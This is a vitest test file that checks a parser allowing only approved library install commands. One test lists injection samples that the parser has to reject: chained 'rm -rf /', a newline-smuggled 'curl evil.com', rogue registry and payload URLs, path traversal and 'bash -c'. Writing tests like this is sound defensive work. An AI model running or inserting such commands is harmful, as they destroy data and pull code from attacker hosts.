import { describe, expect, it } from 'vitest'
import {
  buildTransitionsDevAddCommand,
  ECOSYSTEM_LIBRARIES,
  isAllowedLibraryInstallCommand,
  parseAllowedLibraryInstallCommand
} from './ecosystemLibraries'
import { CURATED_UPSTREAM_SKILLS } from './skillsCatalog'

describe('parseAllowedLibraryInstallCommand', () => {
  it('accepts all catalog CLI install commands and curated upstream skills', () => {
    for (const lib of ECOSYSTEM_LIBRARIES) {
      if (lib.installCommand.startsWith('https://')) {
        expect(isAllowedLibraryInstallCommand(lib.installCommand)).toBe(false)
        continue
      }
      const parsed = parseAllowedLibraryInstallCommand(lib.installCommand)
      expect(parsed, `Expected ${lib.id} installCommand to parse`).not.toBeNull()
      for (const sample of lib.sampleInstallCommands ?? []) {
        expect(
          parseAllowedLibraryInstallCommand(sample.command),
          `Expected ${lib.id} sample "${sample.command}" to parse`
        ).not.toBeNull()
      }
    }

    for (const skill of CURATED_UPSTREAM_SKILLS) {
      const parsed = parseAllowedLibraryInstallCommand(skill.installCommand)
      expect(parsed).toEqual({
        bin: 'npx',
        args: ['-y', 'skills', 'add', expect.stringMatching(/^[^/]+\/[^/]+$/)]
      })
    }
  })

  it('parses quoted HTTPS registry URLs cleanly without retaining quotes', () => {
    expect(
      parseAllowedLibraryInstallCommand('npx -y shadcn@latest add "https://www.beautifului.dev/r/thinking-state.json"')
    ).toEqual({
      bin: 'npx',
      args: ['-y', 'shadcn@latest', 'add', 'https://www.beautifului.dev/r/thinking-state.json']
    })

    const cmd = buildTransitionsDevAddCommand('confetti-burst')
    expect(cmd).toBe('npx -y transitions-dev@latest add confetti-burst')
    expect(parseAllowedLibraryInstallCommand(cmd)).toEqual({
      bin: 'npx',
      args: ['-y', 'transitions-dev@latest', 'add', 'confetti-burst']
    })
  })

  it('rejects shell metacharacters, flag injection, untrusted registry URLs, and arbitrary binaries', () => {
    const attacks = [
      'npm install lodash --registry=https://evil.test',
      'npm install file:../evil',
      'npm install sonner && rm -rf /',
      'npm install sonner\ncurl evil.com',
      'npx -y shadcn@latest add "https://evil.example/payload.json"',
      'npx -y shadcn@latest add https://www.beautifului.dev/r/thinking-state.json?token=1',
      'npx -y boardui@latest add --help',
      'npx -y transitions-dev@latest add unknown-slug',
      'npx -y skills add owner/../../evil',
      'npx -y @21st-dev/cli@latest install --yes',
      'bash -c "echo pwn"',
      'npx -y evil-pkg@latest init'
    ]
    for (const attack of attacks) {
      expect(parseAllowedLibraryInstallCommand(attack), `Expected rejection for: ${attack}`).toBeNull()
      expect(isAllowedLibraryInstallCommand(attack)).toBe(false)
    }
    expect(buildTransitionsDevAddCommand('not-a-real-slug')).toBeNull()
  })
})
